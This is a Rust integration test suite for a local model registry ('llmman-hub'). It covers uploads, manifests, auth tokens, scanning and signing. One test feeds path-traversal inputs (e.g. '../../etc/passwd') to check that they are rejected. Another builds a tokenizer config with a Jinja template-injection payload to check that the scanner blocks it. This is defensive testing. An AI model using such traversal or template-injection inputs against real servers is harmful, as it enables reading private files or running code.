//! llmman-hub end to end, in process: the server listens on 127.0.0.1:0 over a
//! temp directory and the tests speak plain HTTP to it. No network, no docker.
//! Checks that need cosign, python or docker are in packaging/hub-conformance.sh.

use std::path::Path;
use std::sync::Arc;

mod common;

use common::{prng, safetensors, sha};
use llmman::hub::registry::{Hub, HubOptions};
use llmman::hub::scan::{ScanMode, ScanPolicy};
use llmman::hub::server::{Limits, ServeConfig};
use llmman::scan::Severity;
use serde_json::{json, Value};

struct Srv {
    base: String,
    hub: Arc<Hub>,
    dir: tempfile::TempDir,
    c: reqwest::Client,
    _stop: tokio::sync::oneshot::Sender<()>,
}

fn quiet_opts(root: &Path) -> HubOptions {
    let mut o = HubOptions::new(root);
    o.scan = ScanPolicy {
        image_layers: false,
        enabled: true,
        block_on: None,
        mode: ScanMode::Inline,
    };
    o.store.params = llmman::hub::chunker::Params {
        min: 256,
        avg: 1024,
        max: 4096,
    };
    o.store.hash_threads = 2;
    o
}

async fn start() -> Srv {
    start_with(|_| {}).await
}

async fn start_with(configure: impl FnOnce(&mut HubOptions)) -> Srv {
    start_full(configure, Limits::default(), None).await
}

async fn start_full(
    configure: impl FnOnce(&mut HubOptions),
    limits: Limits,
    tls: Option<(std::path::PathBuf, std::path::PathBuf)>,
) -> Srv {
    start_in(tempfile::tempdir().unwrap(), configure, limits, tls).await
}

/// A server over the store in `dir`.
async fn start_in(
    dir: tempfile::TempDir,
    configure: impl FnOnce(&mut HubOptions),
    limits: Limits,
    tls: Option<(std::path::PathBuf, std::path::PathBuf)>,
) -> Srv {
    let mut opts = quiet_opts(dir.path());
    configure(&mut opts);
    let scheme = if tls.is_some() { "https" } else { "http" };
    let hub = tokio::task::spawn_blocking(move || Hub::open(opts).unwrap())
        .await
        .unwrap();
    let (btx, brx) = tokio::sync::oneshot::channel();
    let (stx, srx) = tokio::sync::oneshot::channel::<()>();
    let h = hub.clone();
    tokio::spawn(async move {
        llmman::hub::serve(
            h,
            ServeConfig {
                listen: "127.0.0.1:0".parse().unwrap(),
                tls,
                limits,
            },
            Some(btx),
            async move {
                let _ = srx.await;
            },
        )
        .await
        .unwrap();
    });
    let addr = brx.await.unwrap();
    Srv {
        base: format!("{scheme}://{addr}"),
        hub,
        dir,
        c: reqwest::Client::builder()
            .danger_accept_invalid_certs(true)
            .build()
            .unwrap(),
        _stop: stx,
    }
}

impl Srv {
    fn url(&self, p: &str) -> String {
        format!("{}{p}", self.base)
    }

    async fn push_blob(&self, repo: &str, data: &[u8]) -> String {
        let d = format!("sha256:{}", sha(data));
        let r = self
            .c
            .post(self.url(&format!("/v2/{repo}/blobs/uploads/?digest={d}")))
            .body(data.to_vec())
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
        d
    }

    async fn push_manifest(&self, repo: &str, reference: &str, body: &Value) -> reqwest::Response {
        self.c
            .put(self.url(&format!("/v2/{repo}/manifests/{reference}")))
            .header("content-type", "application/vnd.oci.image.manifest.v1+json")
            .body(serde_json::to_vec(body).unwrap())
            .send()
            .await
            .unwrap()
    }

    /// A model-shaped manifest over `files` (name, bytes), blobs pushed to `repo`.
    async fn push_model(
        &self,
        repo: &str,
        tag: &str,
        files: &[(&str, Vec<u8>)],
    ) -> (String, Value) {
        let cfg = self.push_blob(repo, b"{}").await;
        let mut layers = Vec::new();
        for (name, data) in files {
            let d = self.push_blob(repo, data).await;
            layers.push(json!({
                "mediaType": "application/vnd.cncf.model.weight.v1.raw", "digest": d, "size": data.len(),
                "annotations": { "org.cncf.model.filepath": name, "org.opencontainers.image.title": name },
            }));
        }
        let m = json!({
            "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
            "artifactType": "application/vnd.cncf.model.manifest.v1+json",
            "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
            "layers": layers,
        });
        let r = self.push_manifest(repo, tag, &m).await;
        assert_eq!(r.status(), 201, "{}", r.text().await.unwrap());
        (
            format!("sha256:{}", sha(&serde_json::to_vec(&m).unwrap())),
            m,
        )
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn blob_uploads_monolithic_chunked_and_ranges() {
    let s = start().await;
    let data = prng(1, 300_000);
    let d = format!("sha256:{}", sha(&data));

    // chunked: POST, PATCH, PATCH, PUT
    let r =
        s.c.post(s.url("/v2/o/m/blobs/uploads/"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    let loc = r.headers()["location"].to_str().unwrap().to_string();
    assert!(loc.starts_with("/v2/o/m/blobs/uploads/"));
    assert_eq!(r.headers()["range"], "0-0");
    assert!(r.headers().contains_key("docker-upload-uuid"));
    let r =
        s.c.patch(s.url(&loc))
            .body(data[..100_000].to_vec())
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    assert_eq!(r.headers()["range"], "0-99999");
    // a wrong Content-Range offset is 416 with the current Range
    let r =
        s.c.patch(s.url(&loc))
            .header("content-range", "5-9")
            .body(vec![0u8; 5])
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 416);
    assert_eq!(r.headers()["range"], "0-99999");
    // status query, then resume where the server says
    let r = s.c.get(s.url(&loc)).send().await.unwrap();
    assert_eq!(r.status(), 204);
    assert_eq!(r.headers()["range"], "0-99999");
    let r =
        s.c.patch(s.url(&loc))
            .header("content-range", "100000-199999")
            .body(data[100_000..200_000].to_vec())
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    let r =
        s.c.put(s.url(&format!("{loc}?digest={d}")))
            .body(data[200_000..].to_vec())
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 201);
    assert_eq!(r.headers()["docker-content-digest"], d.as_str());
    assert_eq!(
        r.headers()["location"],
        format!("/v2/o/m/blobs/{d}").as_str()
    );

    // the stored file is the exact bytes
    let on_disk = std::fs::read(s.dir.path().join("blobs/sha256").join(&d[7..])).unwrap();
    assert_eq!(on_disk, data);

    let r =
        s.c.head(s.url(&format!("/v2/o/m/blobs/{d}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["content-length"], "300000");
    assert_eq!(r.headers()["etag"], format!("\"{d}\"").as_str());
    assert_eq!(r.headers()["accept-ranges"], "bytes");
    // ranges at every edge
    for (range, status, want) in [
        ("bytes=0-0", 206, &data[0..1]),
        ("bytes=299999-299999", 206, &data[299_999..]),
        ("bytes=299990-", 206, &data[299_990..]),
        ("bytes=-10", 206, &data[299_990..]),
        ("bytes=100-199", 206, &data[100..200]),
        ("bytes=0-99999999", 206, &data[..]),
    ] {
        let r =
            s.c.get(s.url(&format!("/v2/o/m/blobs/{d}")))
                .header("range", range)
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), status, "{range}");
        assert_eq!(r.bytes().await.unwrap().as_ref(), want, "{range}");
    }
    let r =
        s.c.get(s.url(&format!("/v2/o/m/blobs/{d}")))
            .header("range", "bytes=300000-")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 416);
    assert_eq!(r.headers()["content-range"], "bytes */300000");

    // a blob of another repository is not visible here
    assert_eq!(
        s.c.head(s.url(&format!("/v2/o/other/blobs/{d}")))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let r =
        s.c.get(s.url(&format!("/v2/o/other/blobs/{d}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
    let body: Value = r.json().await.unwrap();
    assert_eq!(body["errors"][0]["code"], "BLOB_UNKNOWN");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_digest_mismatch_is_rejected_and_stores_nothing() {
    let s = start().await;
    let wrong = format!("sha256:{}", "0".repeat(64));
    let r =
        s.c.post(s.url(&format!("/v2/o/m/blobs/uploads/?digest={wrong}")))
            .body("hello")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400);
    let body: Value = r.json().await.unwrap();
    assert_eq!(body["errors"][0]["code"], "DIGEST_INVALID");
    assert!(std::fs::read_dir(s.dir.path().join("blobs/sha256"))
        .unwrap()
        .next()
        .is_none());
    // the same through a session
    let r =
        s.c.post(s.url("/v2/o/m/blobs/uploads/"))
            .send()
            .await
            .unwrap();
    let loc = r.headers()["location"].to_str().unwrap().to_string();
    let r =
        s.c.put(s.url(&format!("{loc}?digest={wrong}")))
            .body("hello")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400);
    assert!(std::fs::read_dir(s.dir.path().join("blobs/sha256"))
        .unwrap()
        .next()
        .is_none());
    // a malformed digest is DIGEST_INVALID too
    let r =
        s.c.post(s.url("/v2/o/m/blobs/uploads/?digest=sha256:xyz"))
            .body("x")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 400);
    // and the session is gone
    let r = s.c.get(s.url(&loc)).send().await.unwrap();
    assert_eq!(r.status(), 404);
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "BLOB_UPLOAD_UNKNOWN"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn concurrent_pushes_of_overlapping_content_are_safe() {
    let s = Arc::new(start().await);
    let shared: Vec<Vec<u8>> = (0..6)
        .map(|i| prng(100 + i, 200_000 + i as usize * 1000))
        .collect();
    let mut tasks = Vec::new();
    for t in 0..12u64 {
        let s = s.clone();
        let shared = shared.clone();
        tasks.push(tokio::spawn(async move {
            let repo = format!("race/r{}", t % 3);
            for (i, b) in shared.iter().enumerate() {
                if (i as u64 + t).is_multiple_of(2) {
                    s.push_blob(&repo, b).await;
                }
            }
            s.push_blob(&repo, &prng(1000 + t, 50_000)).await;
        }));
    }
    for t in tasks {
        t.await.unwrap();
    }
    for b in &shared {
        let p = s.dir.path().join("blobs/sha256").join(sha(b));
        assert_eq!(
            std::fs::read(&p).unwrap(),
            *b,
            "blob corrupted by concurrent pushes"
        );
    }
    let n = std::fs::read_dir(s.dir.path().join("blobs/sha256"))
        .unwrap()
        .count();
    assert_eq!(n, 6 + 12, "every distinct content is stored once");
    assert_eq!(
        std::fs::read_dir(s.dir.path().join("hub/tmp"))
            .unwrap()
            .count(),
        0,
        "no staging file left behind"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn cross_repository_mount() {
    let s = start().await;
    let d = s.push_blob("src/a", b"mounted bytes").await;
    let r =
        s.c.post(s.url(&format!("/v2/dst/b/blobs/uploads/?mount={d}&from=src/a")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 201);
    assert_eq!(r.headers()["docker-content-digest"], d.as_str());
    assert_eq!(
        s.c.head(s.url(&format!("/v2/dst/b/blobs/{d}")))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    // a mount of an unknown blob falls back to an upload session
    let other = format!("sha256:{}", sha(b"unknown"));
    let r =
        s.c.post(s.url(&format!(
            "/v2/dst/b/blobs/uploads/?mount={other}&from=src/a"
        )))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 202);
}

#[tokio::test(flavor = "multi_thread")]
async fn manifest_lifecycle_tags_catalog_referrers_and_error_shapes() {
    let s = start().await;
    let (digest, m) = s
        .push_model("acme/model", "v1", &[("a.txt", b"alpha".to_vec())])
        .await;
    for t in ["v2", "v3", "latest"] {
        let r = s.push_manifest("acme/model", t, &m).await;
        assert_eq!(r.status(), 201);
        assert_eq!(r.headers()["docker-content-digest"], digest.as_str());
    }
    // by tag and by digest
    for reference in ["v1", digest.as_str()] {
        let r =
            s.c.get(s.url(&format!("/v2/acme/model/manifests/{reference}")))
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 200);
        assert_eq!(r.headers()["docker-content-digest"], digest.as_str());
        assert_eq!(
            r.headers()["content-type"],
            "application/vnd.oci.image.manifest.v1+json"
        );
        assert_eq!(r.json::<Value>().await.unwrap()["layers"][0]["size"], 5);
    }
    // tags/list with pagination
    let r =
        s.c.get(s.url("/v2/acme/model/tags/list?n=2"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    let link = r.headers()["link"].to_str().unwrap().to_string();
    assert!(
        link.contains("rel=\"next\"") && link.contains("last="),
        "{link}"
    );
    let first: Value = r.json().await.unwrap();
    assert_eq!(first["name"], "acme/model");
    assert_eq!(first["tags"].as_array().unwrap().len(), 2);
    let r =
        s.c.get(s.url("/v2/acme/model/tags/list?n=100&last=v1"))
            .send()
            .await
            .unwrap();
    let rest: Value = r.json().await.unwrap();
    assert!(!rest["tags"].as_array().unwrap().iter().any(|t| t == "v1"));
    // catalog
    let r = s.c.get(s.url("/v2/_catalog")).send().await.unwrap();
    assert!(r.json::<Value>().await.unwrap()["repositories"]
        .as_array()
        .unwrap()
        .iter()
        .any(|r| r == "acme/model"));
    // referrers: a manifest naming the first as subject
    let sig_blob = s.push_blob("acme/model", b"{\"sbom\":1}").await;
    let referrer = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "artifactType": "application/vnd.example.sbom",
        "config": { "mediaType": "application/vnd.oci.empty.v1+json", "digest": s.push_blob("acme/model", b"{}").await, "size": 2 },
        "layers": [{ "mediaType": "application/json", "digest": sig_blob, "size": 10 }],
        "subject": { "mediaType": "application/vnd.oci.image.manifest.v1+json", "digest": digest, "size": 1 },
    });
    let rd = format!("sha256:{}", sha(&serde_json::to_vec(&referrer).unwrap()));
    let r = s.push_manifest("acme/model", &rd, &referrer).await;
    assert_eq!(r.status(), 201);
    assert_eq!(r.headers()["oci-subject"], digest.as_str());
    let r =
        s.c.get(s.url(&format!("/v2/acme/model/referrers/{digest}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(
        r.headers()["content-type"],
        "application/vnd.oci.image.index.v1+json"
    );
    let idx: Value = r.json().await.unwrap();
    let found: Vec<&Value> = idx["manifests"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|m| m["artifactType"] == "application/vnd.example.sbom")
        .collect();
    assert_eq!(found.len(), 1);
    let r =
        s.c.get(s.url(&format!(
            "/v2/acme/model/referrers/{digest}?artifactType=application/vnd.example.sbom"
        )))
        .send()
        .await
        .unwrap();
    assert_eq!(r.headers()["oci-filters-applied"], "artifactType");
    assert_eq!(
        r.json::<Value>().await.unwrap()["manifests"]
            .as_array()
            .unwrap()
            .len(),
        1
    );
    let r =
        s.c.get(s.url(&format!(
            "/v2/acme/model/referrers/{digest}?artifactType=application/none"
        )))
        .send()
        .await
        .unwrap();
    assert!(r.json::<Value>().await.unwrap()["manifests"]
        .as_array()
        .unwrap()
        .is_empty());
    // error shapes
    let r =
        s.c.get(s.url("/v2/acme/model/manifests/nope"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "MANIFEST_UNKNOWN"
    );
    let r =
        s.c.get(s.url("/v2/acme/never/manifests/v1"))
            .send()
            .await
            .unwrap();
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "NAME_UNKNOWN"
    );
    let bad = json!({ "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "x", "digest": format!("sha256:{}", "1".repeat(64)), "size": 2 }, "layers": [] });
    let r = s.push_manifest("acme/model", "broken", &bad).await;
    assert_eq!(r.status(), 404);
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "MANIFEST_BLOB_UNKNOWN"
    );
    let r = s
        .push_manifest("acme/model", &format!("sha256:{}", "2".repeat(64)), &m)
        .await;
    assert_eq!(r.status(), 400);
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "DIGEST_INVALID"
    );
    // delete a tag, then the digest
    let r =
        s.c.delete(s.url("/v2/acme/model/manifests/v2"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    assert_eq!(
        s.c.get(s.url("/v2/acme/model/manifests/v2"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        s.c.get(s.url("/v2/acme/model/manifests/v1"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    let r =
        s.c.delete(s.url(&format!("/v2/acme/model/manifests/{digest}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 202);
    assert_eq!(
        s.c.get(s.url("/v2/acme/model/manifests/v1"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn names_and_paths_from_clients_never_escape_their_root() {
    let s = start().await;
    for bad in [
        "A/B", "a//b", "a%2Fb", "a%00b", "a%5Cb", "a%20b", "-a", "a-",
    ] {
        let r =
            s.c.post(s.url(&format!("/v2/{bad}/blobs/uploads/")))
                .send()
                .await
                .unwrap();
        assert!(
            matches!(r.status().as_u16(), 400 | 404),
            "{bad}: {}",
            r.status()
        );
    }
    // upload ids are 32 hex digits and nothing else
    for id in [
        "../../etc/passwd",
        "..%2f..%2fx",
        "0000",
        "g".repeat(32).as_str(),
    ] {
        let r =
            s.c.get(s.url(&format!("/v2/o/m/blobs/uploads/{id}")))
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 404, "{id}");
    }
    // an upload belongs to its repository
    let r =
        s.c.post(s.url("/v2/o/m/blobs/uploads/"))
            .send()
            .await
            .unwrap();
    let id = r.headers()["docker-upload-uuid"]
        .to_str()
        .unwrap()
        .to_string();
    let r =
        s.c.get(s.url(&format!("/v2/o/other/blobs/uploads/{id}")))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
    // Hugging Face file paths in a commit
    s.c.post(s.url("/api/repos/create"))
        .json(&json!({ "name": "m", "organization": "o" }))
        .send()
        .await
        .unwrap();
    for path in ["../evil.txt", "/etc/passwd", "a/../../b", "a\\b", "C:/x"] {
        let ndjson = format!(
            "{}\n{}\n",
            json!({ "key": "header", "value": { "summary": "x", "description": "" } }),
            json!({ "key": "file", "value": { "content": "eA==", "path": path, "encoding": "base64" } })
        );
        let r =
            s.c.post(s.url("/api/models/o/m/commit/main"))
                .header("content-type", "application/x-ndjson")
                .body(ndjson)
                .send()
                .await
                .unwrap();
        assert_eq!(r.status(), 400, "{path}");
    }
    let r =
        s.c.get(s.url("/o/m/resolve/main/..%2F..%2Fetc%2Fpasswd"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
    assert!(!s.dir.path().parent().unwrap().join("evil.txt").exists());
    // nothing was written outside the data directory
    let r =
        s.c.get(s.url("/hub/v1/scans/..%2f..%2fx?repo=acme/m"))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 404);
}

const TOKENS: &str = r#"
[[tokens]]
name = "writer"
token = "hf_writer_secret"
grants = [ { repo = "acme/*", access = "write" } ]
[[tokens]]
name = "reader"
token = "reader-secret"
grants = [ { repo = "**", access = "read" } ]
"#;

#[tokio::test(flavor = "multi_thread")]
async fn tokens_scopes_the_docker_token_flow_and_anonymous_pull() {
    let s = start_with(|o| o.auth_toml = Some(TOKENS.into())).await;
    // challenge
    let r = s.c.get(s.url("/v2/")).send().await.unwrap();
    assert_eq!(r.status(), 401);
    let ch = r.headers()["www-authenticate"]
        .to_str()
        .unwrap()
        .to_string();
    assert!(
        ch.starts_with("Bearer realm=\"http://127.0.0.1:")
            && ch.contains("/v2/token\"")
            && ch.contains("service=\"llmman-hub\""),
        "{ch}"
    );
    assert_eq!(
        r.json::<Value>().await.unwrap()["errors"][0]["code"],
        "UNAUTHORIZED"
    );
    // push needs a write grant on that repository
    let put = |tok: &str, repo: &str| {
        s.c.post(s.url(&format!(
            "/v2/{repo}/blobs/uploads/?digest=sha256:{}",
            sha(b"x")
        )))
        .bearer_auth(tok)
        .body("x")
        .send()
    };
    assert_eq!(
        put("hf_writer_secret", "acme/m").await.unwrap().status(),
        201
    );
    assert_eq!(
        put("hf_writer_secret", "other/m").await.unwrap().status(),
        403
    );
    assert_eq!(put("reader-secret", "acme/m").await.unwrap().status(), 403);
    assert_eq!(put("wrong", "acme/m").await.unwrap().status(), 401);
    // pull with read; an anonymous pull is refused
    let d = format!("sha256:{}", sha(b"x"));
    let pull = |tok: Option<&str>| {
        let mut r = s.c.get(s.url(&format!("/v2/acme/m/blobs/{d}")));
        if let Some(t) = tok {
            r = r.bearer_auth(t);
        }
        r.send()
    };
    assert_eq!(pull(Some("reader-secret")).await.unwrap().status(), 200);
    assert_eq!(pull(None).await.unwrap().status(), 401);
    // the token flow: Basic credentials in, a scoped bearer token out
    let r = s
        .c
        .get(s.url("/v2/token?service=llmman-hub&scope=repository:acme/m:pull,push&scope=repository:other/m:pull,push"))
        .basic_auth("anyone", Some("hf_writer_secret"))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    let tok = r.json::<Value>().await.unwrap()["token"]
        .as_str()
        .unwrap()
        .to_string();
    assert_eq!(put(&tok, "acme/m").await.unwrap().status(), 201);
    assert_eq!(
        put(&tok, "other/m").await.unwrap().status(),
        403,
        "the issued token only carries what the credentials allowed"
    );
    assert_eq!(
        s.c.get(s.url("/v2/token")).send().await.unwrap().status(),
        401
    );
    // an issued token does not renew itself
    let renewed =
        s.c.get(s.url("/v2/token?scope=repository:acme/m:pull"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap();
    assert_eq!(renewed.status(), 401);
    // a token file with anonymous pull on
    let open = start_with(|o| {
        o.auth_toml = Some(TOKENS.into());
        o.anonymous_pull = true;
    })
    .await;
    assert_eq!(
        open.c.get(open.url("/v2/")).send().await.unwrap().status(),
        200
    );
    assert_eq!(
        open.c
            .post(open.url("/v2/acme/m/blobs/uploads/"))
            .send()
            .await
            .unwrap()
            .status(),
        401
    );
    // Hugging Face style tokens on the HF API
    let r =
        s.c.get(s.url("/api/whoami-v2"))
            .bearer_auth("hf_writer_secret")
            .send()
            .await
            .unwrap();
    assert_eq!(r.json::<Value>().await.unwrap()["name"], "writer");
    let r =
        s.c.get(s.url("/api/whoami-v2"))
            .bearer_auth("bad")
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 401);
}

const POISONED: &str = r#"{"chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}"}"#;

fn scanning(o: &mut HubOptions) {
    o.scan = ScanPolicy {
        image_layers: false,
        enabled: true,
        block_on: Some(Severity::High),
        mode: ScanMode::Inline,
    };
}

#[tokio::test(flavor = "multi_thread")]
async fn a_blocked_file_denies_the_manifest_and_the_commit_and_results_are_exposed() {
    let s = start_with(scanning).await;
    let bad = s.push_blob("acme/m", POISONED.as_bytes()).await;
    let cfg = s.push_blob("acme/m", b"{}").await;
    let m = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/vnd.cncf.model.weight.config.v1.raw", "digest": bad, "size": POISONED.len(),
                     "annotations": { "org.cncf.model.filepath": "tokenizer_config.json" } }],
    });
    let r = s.push_manifest("acme/m", "v1", &m).await;
    assert_eq!(r.status(), 403);
    let body: Value = r.json().await.unwrap();
    assert_eq!(body["errors"][0]["code"], "DENIED");
    assert!(body["errors"][0]["message"]
        .as_str()
        .unwrap()
        .contains("tokenizer_config.json"));
    assert_eq!(
        s.c.get(s.url("/v2/acme/m/manifests/v1"))
            .send()
            .await
            .unwrap()
            .status(),
        404,
        "a denied manifest is never visible"
    );
    // the result is cached by digest and served
    let r =
        s.c.get(s.url(&format!("/hub/v1/scans/{}?repo=acme/m", &bad[7..])))
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 200);
    let v: Value = r.json().await.unwrap();
    assert_eq!(
        v["results"][0]["scanner"]["rules_version"],
        llmman::scan::RULES_VERSION
    );
    assert!(!v["results"][0]["findings"].as_array().unwrap().is_empty());

    // Hugging Face: a commit that references the file is refused with a message the client prints
    s.c.post(s.url("/api/repos/create"))
        .json(&json!({ "name": "m2", "organization": "acme" }))
        .send()
        .await
        .unwrap();
    let ndjson = format!(
        "{}\n{}\n",
        json!({ "key": "header", "value": { "summary": "x", "description": "" } }),
        json!({ "key": "file", "value": { "content": base64_of(POISONED.as_bytes()), "path": "tokenizer_config.json", "encoding": "base64" } })
    );
    let r =
        s.c.post(s.url("/api/models/acme/m2/commit/main"))
            .header("content-type", "application/x-ndjson")
            .body(ndjson)
            .send()
            .await
            .unwrap();
    assert_eq!(r.status(), 403);
    assert!(r.headers()["x-error-message"]
        .to_str()
        .unwrap()
        .contains("blocked by the scan"));
    let v: Value = r.json().await.unwrap();
    assert!(v["error"].as_str().unwrap().contains("LLMMAN-"), "{v}");
}

fn base64_of(b: &[u8]) -> String {
    use base64::Engine as _;
    base64::engine::general_purpose::STANDARD.encode(b)
}

#[tokio::test(flavor = "multi_thread")]
async fn clean_models_publish_with_a_scan_referrer_and_security_status() {
    let s = start_with(scanning).await;
    let (digest, _) = s
        .push_model(
            "acme/ok",
            "v1",
            &[
                ("config.json", br#"{"a": 1}"#.to_vec()),
                ("model.safetensors", safetensors(3, 5000)),
            ],
        )
        .await;
    let r =
        s.c.get(s.url(&format!(
            "/v2/acme/ok/referrers/{digest}?artifactType=application/vnd.llmman.scan.v1%2Bjson"
        )))
        .send()
        .await
        .unwrap();
    let idx: Value = r.json().await.unwrap();
    assert_eq!(idx["manifests"].as_array().unwrap().len(), 1, "{idx}");
    let scan = idx["manifests"][0]["digest"].as_str().unwrap();
    s.assert_sorted(&format!("/v2/acme/ok/manifests/{scan}"))
        .await;
    let st: Value =
        s.c.get(s.url("/api/models/acme/ok?securityStatus=true"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(st["securityRepoStatus"]["scansDone"], true);
    assert!(st["securityRepoStatus"]["filesWithIssues"]
        .as_array()
        .unwrap()
        .is_empty());
}

#[tokio::test(flavor = "multi_thread")]
async fn async_scan_mode_hides_a_manifest_until_it_passes_and_never_serves_a_blocked_one() {
    let s = start_with(|o| {
        o.scan = ScanPolicy {
            image_layers: false,
            enabled: true,
            block_on: Some(Severity::High),
            mode: ScanMode::Async,
        };
    })
    .await;
    let (_, _) = s
        .push_model(
            "acme/a",
            "good",
            &[("config.json", br#"{"a": 1}"#.to_vec())],
        )
        .await;
    let bad = s.push_blob("acme/a", POISONED.as_bytes()).await;
    let cfg = s.push_blob("acme/a", b"{}").await;
    let m = json!({
        "schemaVersion": 2, "mediaType": "application/vnd.oci.image.manifest.v1+json",
        "config": { "mediaType": "application/vnd.oci.image.config.v1+json", "digest": cfg, "size": 2 },
        "layers": [{ "mediaType": "application/vnd.cncf.model.weight.config.v1.raw", "digest": bad, "size": POISONED.len(),
                     "annotations": { "org.cncf.model.filepath": "tokenizer_config.json" } }],
    });
    let r = s.push_manifest("acme/a", "evil", &m).await;
    assert_eq!(r.status(), 201, "async mode accepts, then decides");
    for _ in 0..100 {
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        if !s.hub.quarantined("acme/a", "evil") {
            break;
        }
    }
    assert_eq!(
        s.c.get(s.url("/v2/acme/a/manifests/evil"))
            .send()
            .await
            .unwrap()
            .status(),
        404,
        "a blocked file is never served"
    );
    for _ in 0..100 {
        if s.c
            .get(s.url("/v2/acme/a/manifests/good"))
            .send()
            .await
            .unwrap()
            .status()
            == 200
        {
            return;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    panic!("the clean manifest was never published");
}

#[tokio::test(flavor = "multi_thread")]
async fn every_manifest_is_signed_in_cosign_layout_and_the_key_is_published() {
    let s = start_with(|o| o.sign_auto = true).await;
    let (digest, _) = s
        .push_model("acme/s", "v1", &[("a.txt", b"x".to_vec())])
        .await;
    let keys: Value =
        s.c.get(s.url("/hub/v1/keys"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    let pem = keys["keys"][0]["public_key_pem"].as_str().unwrap();
    let mut trust = llmman::hub::sign::TrustSet::default();
    trust.add_pem("hub", pem).unwrap();
    let tag = llmman::hub::sign::signature_tag(&digest);
    s.assert_sorted(&format!("/v2/acme/s/manifests/{tag}"))
        .await;
    let sm: Value =
        s.c.get(s.url(&format!("/v2/acme/s/manifests/{tag}")))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(
        sm["config"]["mediaType"],
        "application/vnd.oci.image.config.v1+json"
    );
    let layer = &sm["layers"][0];
    assert_eq!(
        layer["mediaType"],
        "application/vnd.dev.cosign.simplesigning.v1+json"
    );
    let payload =
        s.c.get(s.url(&format!(
            "/v2/acme/s/blobs/{}",
            layer["digest"].as_str().unwrap()
        )))
        .send()
        .await
        .unwrap()
        .bytes()
        .await
        .unwrap();
    let sig = base64::Engine::decode(
        &base64::engine::general_purpose::STANDARD,
        layer["annotations"]["dev.cosignproject.cosign/signature"]
            .as_str()
            .unwrap(),
    )
    .unwrap();
    assert!(
        trust.verify(&payload, &sig).is_some(),
        "the published key verifies the signature"
    );
    let p: Value = serde_json::from_slice(&payload).unwrap();
    assert_eq!(
        p["critical"]["image"]["docker-manifest-digest"],
        digest.as_str()
    );
    assert_eq!(p["critical"]["type"], "cosign container image signature");
    assert!(p["critical"]["identity"]["docker-reference"]
        .as_str()
        .unwrap()
        .ends_with("/acme/s"));
    // the signature is a referrer of what it signs
    let idx: Value =
        s.c.get(s.url(&format!("/v2/acme/s/referrers/{digest}")))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert!(idx["manifests"]
        .as_array()
        .unwrap()
        .iter()
        .any(|m| m["artifactType"] == "application/vnd.dev.cosign.simplesigning.v1+json"));
    // and the HF side reports it
    let sg: Value =
        s.c.get(s.url("/api/models/acme/s/signatures/main"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
    assert_eq!(sg["signed"], true);
    assert_eq!(sg["verified"], true);
}

